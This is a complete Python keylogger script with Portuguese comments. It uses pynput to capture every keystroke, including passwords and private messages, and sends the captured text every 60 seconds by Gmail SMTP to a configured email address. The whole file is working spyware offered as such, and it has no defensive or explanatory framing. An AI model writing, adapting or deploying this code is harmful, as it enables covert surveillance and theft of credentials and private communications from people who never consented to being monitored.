from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#CONFIGURAÇÃO DE EMAIL
EMAIL_ORIGEM = "XXX_YYY_ZZZ@gmail.com"
EMAIL_DESTINO = "XXX_YYY_ZZZ@gmail.com"
SENHA_EMAIL = "senha do do aplicativo de mesagens automatica deo email"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = 'Ddos capturado pelo keylogger'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            with smtplib.SMTP('smtp.gmail.com', 587) as server:
                server.starttls()
                server.login(EMAIL_ORIGEM, SENHA_EMAIL)
                server.send_message(msg)
                server.quit()
                print("Email enviado com sucesso!")
        except Exception as e:
            print(f"Erro ao enviar email: {e}")

        log = ""

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()


def on_press(key):

    global log
    try:
        # se for uma tecla "normal" (letra, número, símbolo)
        log += key.char
    except AttributeError:
        # se for uma tecla especial (enter, space, etc.)
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            # Ignora control, shift, etc...
            pass

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()

